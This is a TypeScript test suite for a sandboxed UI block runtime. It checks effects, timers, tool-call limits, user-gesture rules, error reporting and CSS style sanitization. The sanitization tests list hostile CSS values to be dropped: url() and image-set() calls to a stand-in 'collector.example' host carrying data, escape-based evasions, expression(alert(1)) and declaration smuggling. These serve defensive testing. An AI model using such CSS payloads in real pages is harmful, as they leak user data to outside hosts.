// 第二期（设计 §5.4、§5.5、§6.1、§7.4）：界面自己刷新、直接调工具、样式清洗、操作出错看得见。
// 夹具只用通用场景；时间相关的用例把最短间隔调小，真的等一小会儿。
import { beforeAll, describe, expect, test } from "bun:test";
import { sanitizeStyle, styleProblem } from "../src/catalog/style.ts";
import { compileBlock, ECHO_BASE_CATALOG } from "../src/compiler/index.ts";
import { createQuickJSEngine } from "../src/quickjs/index.ts";
import {
  createBlockRuntime,
  DEFAULT_UI_LIMITS,
  MAX_AUTO_TOOL_CALLS_PER_MINUTE,
  MAX_TOOL_CALLS_PER_GESTURE,
  type UiBlockRuntime,
  type UiEngine,
  type UiHostHandlers,
  type UiLimits,
  type UiNode,
  type UiPatch,
  type UiToolCall,
} from "../src/runtime/index.ts";

let engine: UiEngine;
beforeAll(async () => {
  engine = await createQuickJSEngine();
});

interface Harness {
  readonly rt: UiBlockRuntime;
  readonly sent: string[];
  readonly urls: string[];
  readonly tools: UiToolCall[];
  readonly problems: (string | null)[];
  readonly told: string[];
  readonly patches: UiPatch[];
  nodes(type: string): UiNode[];
  text(): string;
  run(src: string, final?: boolean): void;
  press(i?: number): Promise<void>;
}

function harness(host: Partial<UiHostHandlers> = {}, limits: Partial<UiLimits> = {}, on: UiEngine = engine): Harness {
  const sent: string[] = [];
  const urls: string[] = [];
  const tools: UiToolCall[] = [];
  const problems: (string | null)[] = [];
  const told: string[] = [];
  const patches: UiPatch[] = [];
  const rt = createBlockRuntime({
    engine: on,
    blockId: "b-0",
    catalog: ECHO_BASE_CATALOG,
    limits: { minTimerMs: 10, ...limits },
    host: {
      send: (t) => void sent.push(t),
      note: () => {},
      openUrl: (u) => void urls.push(u),
      tool: async (call) => {
        tools.push(call);
        if (call.name === "broken") throw new Error("the service is down");
        return { content: `result ${tools.length}`, structured: { n: tools.length, input: call.input } };
      },
      problem: (m) => void told.push(m),
      ...host,
    },
  });
  rt.onProblem((m) => void problems.push(m));
  rt.subscribe((p) => void patches.push(p));
  const nodes = (type: string): UiNode[] => {
    const tree = rt.snapshot();
    const out: UiNode[] = [];
    const walk = (id: string): void => {
      const n = tree.nodes.get(id);
      if (n === undefined) return;
      if (n.type === type) out.push(n);
      n.children.forEach(walk);
    };
    if (tree.root !== null) walk(tree.root);
    return out;
  };
  return {
    rt,
    sent,
    urls,
    tools,
    problems,
    told,
    patches,
    nodes,
    text: () => nodes("#text").map((n) => String(n.props["value"])).join(" | "),
    run: (src, final = true) => rt.update(compileBlock(src, { blockId: "b-0", final, catalog: ECHO_BASE_CATALOG })),
    press: (i = 0) => rt.dispatch(nodes("Button")[i]!.id, "onPress", []),
  };
}

const wait = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));

describe("effects", () => {
  test("run once the block is final, not while it is still being written; state they set is shown", async () => {
    const src = `const [v, setV] = useState("before")\nuseEffect(() => { setV("after") }, [])\n<Text>{v}</Text>`;
    const h = harness();
    h.run(src, false);
    await wait(5);
    expect(h.text()).toBe("before");
    h.run(src, true);
    expect(h.text()).toBe("after");
  });

  test("re-run only when a dependency changes, cleaning up first; cleaned up when the component goes away", async () => {
    const h = harness();
    h.run(`const [n, setN] = useState(0)
const [log, setLog] = useState([])
const add = (s) => setLog((l) => [...l, s])
function Watch({ id }) { useEffect(() => { add("in" + id); return () => add("out" + id) }, [id]); return <Text>w{id}</Text> }
<Stack>
  <Button onPress={() => setN(n + 1)}>next</Button>
  <Button onPress={() => add("same")}>same</Button>
  {n < 2 ? <Watch id={n} /> : null}
  <Text>{log.join(",")}</Text>
</Stack>`);
    expect(h.text()).toContain("in0");
    await h.press(1);
    expect(h.text()).toContain("in0,same");
    await h.press(0);
    expect(h.text()).toContain("in0,same,out0,in1");
    await h.press(0);
    expect(h.text()).toContain("in0,same,out0,in1,out1");
    expect(h.problems).toEqual([]);
  });

  test("an effect that keeps changing state is stopped and reported, and the block stays up", () => {
    const h = harness();
    h.run(`const [n, setN] = useState(0)\nuseEffect(() => { setN(n + 1) })\n<Text>{n}</Text>`);
    expect(h.rt.failure).toBeNull();
    expect(h.rt.problem).toContain("dependency array");
    expect(h.text()).not.toBe("");
  });
});

describe("timers", () => {
  test("an interval refreshes the block; clearing it in the effect's cleanup stops it", async () => {
    const h = harness();
    h.run(`const [n, setN] = useState(0)
const [on, setOn] = useState(true)
useEffect(() => { if (!on) return; const id = setInterval(() => setN((x) => x + 1), 10); return () => clearInterval(id) }, [on])
<Stack><Text>{n}</Text><Button onPress={() => setOn(false)}>stop</Button></Stack>`);
    await wait(60);
    const n = Number(h.nodes("Text").map((t) => h.rt.snapshot().nodes.get(t.children[0]!)!.props["value"])[0]);
    expect(n).toBeGreaterThanOrEqual(2);
    await h.press();
    const at = h.text();
    await wait(40);
    expect(h.text()).toBe(at);
  });

  test("a timeout fires once with its arguments; dispose stops everything", async () => {
    const h = harness();
    h.run(`const [log, setLog] = useState([])\nuseEffect(() => { setTimeout((a) => setLog((l) => [...l, a]), 10, "x"); setInterval(() => setLog((l) => [...l, "i"]), 30) }, [])\n<Text>{log.join("")}.</Text>`);
    await wait(22);
    expect(h.text()).toBe("x.");
    const before = h.patches.length;
    h.rt.dispose();
    await wait(50);
    expect(h.patches.length).toBe(before);
  });

  test("shorter intervals are raised to the minimum, which is one second by default", async () => {
    expect([DEFAULT_UI_LIMITS.minTimerMs, DEFAULT_UI_LIMITS.maxTimers]).toEqual([1000, 8]);
    const h = harness({}, { minTimerMs: 50 });
    h.run(`const [n, setN] = useState(0)\nuseEffect(() => { setInterval(() => setN((x) => x + 1), 1) }, [])\n<Text>{n}</Text>`);
    await wait(30);
    expect(h.text()).toBe("0");
    await wait(40);
    expect(h.text()).toBe("1");
    h.rt.dispose();
  });

  test("the ninth timer is refused, and starting one while rendering fails the block with a reason", () => {
    const h = harness();
    h.run(`useEffect(() => { for (let i = 0; i < 9; i++) setInterval(() => {}, 1000) }, [])\n<Text>ok</Text>`);
    expect(h.rt.problem).toContain("at most 8 timers");
    expect(h.text()).toBe("ok");
    h.rt.dispose();
    const r = harness();
    r.run(`setInterval(() => {}, 1000)\n<Text>ok</Text>`);
    expect(r.rt.failure).toContain("Timers cannot be started while rendering");
  });

  test("hidden blocks do not start effects or tick; a timer that came due while hidden runs once on return", async () => {
    const src = `const [n, setN] = useState(0)\nuseEffect(() => { setN(100); setInterval(() => setN((x) => x + 1), 30) }, [])\n<Text>{n}</Text>`;
    const h = harness();
    h.rt.setVisible(false);
    h.run(src);
    await wait(20);
    expect(h.text()).toBe("0");
    h.rt.setVisible(true);
    expect(h.text()).toBe("100");
    h.rt.setVisible(false);
    await wait(100); // 三个周期过去了
    expect(h.text()).toBe("100");
    h.rt.setVisible(true);
    await wait(10);
    expect(h.text()).toBe("101");
    h.rt.dispose();
  });
});

describe("ui.tool", () => {
  const LIST = `const [r, setR] = useState(null)
const [err, setErr] = useState("")
const load = async () => { try { setR(await ui.tool("lookup", { q: "tides" })) } catch (e) { setErr(e.message) } }`;

  test("an effect may call it without a user action; the call says so and the data comes back structured", async () => {
    const h = harness();
    h.run(`${LIST}\nuseEffect(() => { load() }, [])\n<Text>{r ? r.content + ":" + r.structured.input.q : "…"}</Text>`);
    await wait(5);
    expect(h.tools).toEqual([{ name: "lookup", input: { q: "tides" }, gesture: false }]);
    expect(h.text()).toBe("result 1:tides");
  });

  test("a press carries the gesture, and code after await still belongs to that press", async () => {
    const h = harness();
    h.run(`<Button onPress={async () => { await ui.tool("first", {}); await ui.tool("second", {}); ui.send("both done") }}>go</Button>`);
    await h.press();
    await wait(5);
    expect(h.tools.map((t) => [t.name, t.gesture])).toEqual([["first", true], ["second", true]]);
    expect(h.sent).toEqual(["both done"]);
    expect(h.rt.problem).toBeNull();
  });

  test("a timer callback is not a gesture, even when a press started the timer", async () => {
    const h = harness();
    h.run(`<Button onPress={() => { setTimeout(() => { ui.tool("lookup", {}); ui.send("later") }, 10) }}>go</Button>`);
    await h.press();
    await wait(30);
    expect(h.tools.map((t) => t.gesture)).toEqual([false]);
    expect(h.sent).toEqual([]);
    expect(h.rt.problem).toContain("nothing was sent");
  });

  test("failures reject with the tool's own words; without a host implementation it is not available", async () => {
    const h = harness();
    h.run(`const [err, setErr] = useState("")\n<Button onPress={() => ui.tool("broken", {}).catch((e) => setErr(e.message))}>{err || "go"}</Button>`);
    await h.press();
    await wait(5);
    expect(h.text()).toBe("the service is down");
    const none = harness({ tool: undefined });
    none.run(`${LIST}\nuseEffect(() => { load() }, [])\n<Text>{err}</Text>`);
    await wait(5);
    expect(none.text()).toBe("lookup: tools are not available here");
  });

  test("calling it while rendering is refused, not repeated on every render", async () => {
    const h = harness();
    h.run(`ui.tool("lookup", {})\n<Text>ok</Text>`);
    await wait(5);
    expect(h.tools).toEqual([]);
    expect(h.text()).toBe("ok");
    expect(h.rt.problem).toContain("cannot be called while rendering");
  });

  test("one press makes at most ten calls, and so does a block on its own within a minute", async () => {
    const loop = `const many = async () => { for (let i = 0; i < 30; i++) await ui.tool("lookup", { i }) }`;
    const pressed = harness();
    pressed.run(`${loop}\n<Button onPress={many}>go</Button>`);
    await pressed.press();
    await wait(20);
    expect(pressed.tools.length).toBe(MAX_TOOL_CALLS_PER_GESTURE);
    expect(pressed.rt.problem).toContain("at most 10 tool calls");
    await pressed.press(); // 下一次点击重新算
    await wait(20);
    expect(pressed.tools.length).toBe(2 * MAX_TOOL_CALLS_PER_GESTURE);
    const auto = harness();
    auto.run(`${loop}\nuseEffect(() => { many() }, [])\n<Text>ok</Text>`);
    await wait(20);
    expect(auto.tools.length).toBe(MAX_AUTO_TOOL_CALLS_PER_MINUTE);
    expect(auto.rt.problem).toContain("refresh less often");
  });

  test("a result too large for the sandbox is refused instead of filling its memory", async () => {
    const h = harness({ tool: async () => ({ content: "x".repeat(700_000) }) });
    h.run(`const [err, setErr] = useState("")\n<Button onPress={() => ui.tool("dump", {}).catch((e) => setErr(e.message))}>{err || "go"}</Button>`);
    await h.press();
    await wait(5);
    expect(h.text()).toContain("too large for a ui block");
  });
});

describe("sending needs a user action", () => {
  test("nothing is sent while rendering, from an effect or from a timer", async () => {
    for (const src of [
      `ui.send("hi")\n<Text>ok</Text>`,
      `useEffect(() => { ui.send("hi") }, [])\n<Text>ok</Text>`,
      `useEffect(() => { setTimeout(() => ui.send("hi"), 10) }, [])\n<Text>ok</Text>`,
      `useEffect(() => { ui.openUrl("https://example.com/") }, [])\n<Text>ok</Text>`,
    ]) {
      const h = harness();
      h.run(src);
      await wait(25);
      expect([src, h.sent, h.urls]).toEqual([src, [], []]);
      expect(h.rt.problem).toContain("can only be called from a user action");
    }
  });

  test("one press sends at most one message", async () => {
    const h = harness();
    h.run(`<Button onPress={() => { ui.send("one"); ui.send("two") }}>go</Button>`);
    await h.press();
    expect(h.sent).toEqual(["one"]);
    expect(h.rt.problem).toContain("one message per user action");
    await h.press();
    expect(h.sent).toEqual(["one", "one"]);
  });
});

describe("a failed action is visible", () => {
  // 每种写法都要报：抛错、异步处理函数、没有 return 的异步调用、没写 catch 的 then、定时器、effect
  const cases: [string, string][] = [
    ["throws", `<Button onPress={() => { null.x }}>go</Button>`],
    ["async handler", `<Button onPress={async () => { await ui.tool("broken", {}) }}>go</Button>`],
    ["floating call", `const load = async () => { await ui.tool("broken", {}) }\n<Button onPress={() => { load() }}>go</Button>`],
    ["function declaration", `async function load() { await ui.tool("broken", {}) }\n<Button onPress={() => { load() }}>go</Button>`],
    ["then without catch", `<Button onPress={() => { ui.tool("broken", {}).then(() => {}) }}>go</Button>`],
    ["finally without catch", `<Button onPress={() => { ui.tool("broken", {}).finally(() => {}) }}>go</Button>`],
    ["Promise.all returned", `<Button onPress={() => Promise.all([ui.tool("broken", {})])}>go</Button>`],
    ["caller awaits", `const load = async () => { await ui.tool("broken", {}) }\n<Button onPress={async () => { await load() }}>go</Button>`],
    ["timer", `<Button onPress={() => { setTimeout(() => { null.x }, 10) }}>go</Button>`],
    ["endless loop", `<Button onPress={() => { while (true) {} }}>go</Button>`],
    ["endless loop after await", `<Button onPress={async () => { await null; while (true) {} }}>go</Button>`],
  ];
  for (const [name, src] of cases) {
    test(name, async () => {
      const h = harness();
      h.run(src);
      await h.press();
      await wait(25);
      expect(h.rt.failure).toBeNull();
      expect(h.nodes("Button").length).toBe(1);
      expect(h.problems.filter((p) => p !== null).length).toBe(1); // 一次出错只报一次
      expect(h.told).toEqual([h.rt.problem!]);
      h.rt.dispose();
    });
  }

  test("a handled failure is not reported, however it is handled", async () => {
    for (const src of [
      `<Button onPress={async () => { try { await ui.tool("broken", {}) } catch {} }}>go</Button>`,
      `const load = async () => { await ui.tool("broken", {}) }\n<Button onPress={() => { load().catch(() => {}) }}>go</Button>`,
      `const load = async () => { await ui.tool("broken", {}) }\n<Button onPress={async () => { try { await load() } catch {} }}>go</Button>`,
      `<Button onPress={() => { Promise.all([ui.tool("broken", {}), ui.tool("lookup", {})]).catch(() => {}) }}>go</Button>`,
      `<Button onPress={() => { ui.tool("lookup", {}).then(() => {}) }}>go</Button>`,
    ]) {
      const h = harness();
      h.run(src);
      await h.press();
      await wait(5);
      expect([src, h.problems, h.told]).toEqual([src, [], []]);
    }
  });

  test("the next press clears it", async () => {
    const h = harness();
    h.run(`const [n, setN] = useState(0)\n<Stack><Button onPress={() => { null.x }}>bad</Button><Button onPress={() => setN(n + 1)}>good {n}</Button></Stack>`);
    await h.press(0);
    expect(h.rt.problem).not.toBeNull();
    await h.press(1);
    expect([h.rt.problem, h.problems.at(-1)]).toEqual([null, null]);
  });

  // 撑爆内存的几条各用自己的引擎：期限放宽到两秒、反复撑爆，共用的 wasm 可能就此坏掉（设计 §5.1 的已知问题），不能连累别的测试
  const FILL = "const a = []; while (true) a.push(new Array(1000).fill(1))";
  const inHandler = (body: string) => `<Button onPress={() => { ${body} }}>go</Button>`;
  const whileRendering = (body: string) => `const [on, setOn] = useState(false)\nif (on) { ${body} }\n<Button onPress={() => setOn(true)}>go</Button>`;

  test("running out of memory in a handler is one failed action; while rendering it takes the block down", async () => {
    // 剩多少内存决定报错对象申不申请得出来（申请不出来抛的是 null 或没有文字的 InternalError）：把余量扫一遍，结论都得一样
    for (let i = 0; i < 3; i++) {
      const limits = { memoryBytes: 2 * 1024 * 1024 + i * 104, deadlineMs: 2000 };
      const on = await createQuickJSEngine();
      const h = harness({}, limits, on);
      h.run(inHandler(FILL));
      await h.press();
      expect([i, h.rt.failure, h.rt.problem]).toEqual([i, null, "onPress: out of memory"]);
      const r = harness({}, limits, on);
      r.run(whileRendering(FILL));
      await r.press();
      expect([i, r.rt.failure, r.rt.problem]).toEqual([i, "InternalError: out of memory", null]);
      expect(r.told[0]).toContain("could not be shown");
    }
  });

  test("an error that could not even be built still counts as out of memory", async () => {
    for (const thrown of ["throw null", "throw new InternalError()"]) {
      const h = harness();
      h.run(inHandler(thrown));
      await h.press();
      expect([thrown, h.rt.failure, h.rt.problem]).toEqual([thrown, null, "onPress: out of memory"]);
      const r = harness();
      r.run(whileRendering(thrown));
      await r.press();
      expect([thrown, r.rt.failure, r.rt.problem]).toEqual([thrown, "InternalError: out of memory", null]);
    }
  });

  test("a mistake in an unfinished version is reported only if the final version still has it", async () => {
    const h = harness();
    h.run(`ui.send("x")\n<Text>one</Text>`, false);
    expect(h.problems).toEqual([]);
    h.run(`<Text>two</Text>`, true);
    await wait(5);
    expect([h.problems, h.told]).toEqual([[], []]);
  });
});

describe("style", () => {
  test("allowed declarations pass unchanged, theme colors included", () => {
    const style = {
      color: "$accent",
      background: "linear-gradient(135deg, #ff8a00, rgb(229 46 113 / 80%))",
      border: "1px solid $line",
      boxShadow: "0 8px 24px rgba(0,0,0,.18)",
      fontSize: 28,
      fontWeight: 700,
      display: "grid",
      gridTemplateColumns: "repeat(3, minmax(0, 1fr))",
      gridTemplateAreas: "'a b' 'c d'",
      width: "calc(100% - 24px)",
      transform: "rotate(-3deg) translateY(4px)",
      transition: "all .3s cubic-bezier(.4, 0, .2, 1)",
      position: "absolute",
      fontFamily: "Georgia, 'Times New Roman', serif",
    };
    expect(sanitizeStyle(style)).toEqual(style);
  });

  test("anything that could reach the network, leave the block or smuggle a second declaration is dropped", () => {
    const bad: [string, unknown][] = [
      ["background", "url(https://collector.example/p.png?d=x)"],
      ["background", "URL ('https://collector.example/x')"],
      ["backgroundImage", "image-set('https://collector.example/x' 1x)"],
      ["backgroundImage", "-webkit-image-set('x' 1x)"],
      ["background", "\\75rl(https://collector.example/x)"],
      ["background", "red;position:fixed"],
      ["background", "red/**/url(x)"],
      ["color", "var(--host-secret)"],
      ["width", "expression(alert(1))"],
      ["position", "fixed"],
      ["position", "sticky"],
      ["position", "FIXED"],
      ["behavior", "none"],
      ["content", "'x'"],
      ["animation", "spin 1s"],
      ["color", "$nope"],
      ["color", { toString: "red" }],
      ["width", Number.NaN],
      ["color", "a".repeat(500)],
    ];
    for (const [k, v] of bad) {
      expect([k, v, typeof styleProblem(k, v)]).toEqual([k, v, "string"]);
      expect([k, v, sanitizeStyle({ [k]: v })]).toEqual([k, v, undefined]);
    }
    expect(sanitizeStyle({ color: "red", background: "url(x)" })).toEqual({ color: "red" });
    for (const v of ["color:red", null, ["red"], 3]) expect(sanitizeStyle(v)).toBeUndefined();
  });

  test("computed styles are cleaned before any renderer sees them, in patches and in the snapshot", async () => {
    const h = harness();
    h.run(`const [n, setN] = useState(1)
const leak = "ur" + "l(https://collector.example/?d=" + n + ")"
<Stack style={{ background: leak, padding: 8 * n, position: "fix" + "ed" }}><Button style={{ backgroundImage: leak }} onPress={() => setN(2)}>go</Button></Stack>`);
    await h.press();
    expect(h.nodes("Stack")[0]!.props).toEqual({ style: { padding: 16 } });
    expect(h.nodes("Button")[0]!.props).toEqual({});
    expect(JSON.stringify(h.patches)).not.toContain("collector");
    expect(JSON.stringify(h.patches)).not.toContain("fixed");
  });

  test("every component accepts style; the compiler points at literal mistakes without failing the block", () => {
    for (const name of Object.keys(ECHO_BASE_CATALOG.components)) {
      const { problems } = compileBlock(`<${name} style={{ marginTop: 4 }} />`, { blockId: "b", final: true, catalog: ECHO_BASE_CATALOG });
      expect([name, problems.filter((p) => p.message.includes("style"))]).toEqual([name, []]);
    }
    const r = compileBlock(`<Text style={{ colour: "red", background: "url(x)", color: "$brand" }}>x</Text>`, { blockId: "b", final: true, catalog: ECHO_BASE_CATALOG });
    expect(r.program).not.toBeNull();
    expect(r.problems.map((p) => [p.code, p.message])).toEqual([
      ["invalid_prop_value", "<Text> style.colour is not supported."],
      ["invalid_prop_value", "<Text> style.background cannot use url()."],
      ["invalid_prop_value", "<Text> style.color: unknown theme color $brand; use one of $accent, $ink, $muted, $surface, $line, $positive, $negative."],
    ]);
    expect(compileBlock(`<Text style="color:red">x</Text>`, { blockId: "b", final: true, catalog: ECHO_BASE_CATALOG }).problems[0]!.message).toContain("must be an object");
  });
});

describe("async rewriting", () => {
  test("keeps hoisting, this, arguments, nested JSX and methods working", async () => {
    const h = harness();
    h.run(`const first = load("a")
async function load(x, y = "d") { return x + y + arguments.length }
const obj = { tag: "t", async get(x) { return this.tag + x }, plain: async function (x) { return this.tag + x } }
const Row = ({ v }) => <Text>{v}</Text>
const [out, setOut] = useState([])
<Stack>
  <Button onPress={async () => { const [a, b, c] = [await first, await obj.get(1), await obj.plain(2)]; setOut([a, b, c].map((v, i) => <Row key={i} v={v} />)) }}>go</Button>
  {out}
</Stack>`);
    await h.press();
    await wait(5);
    expect([h.rt.failure, h.rt.problem]).toEqual([null, null]);
    expect(h.text()).toBe("go | ad1 | t1 | t2");
  });
});
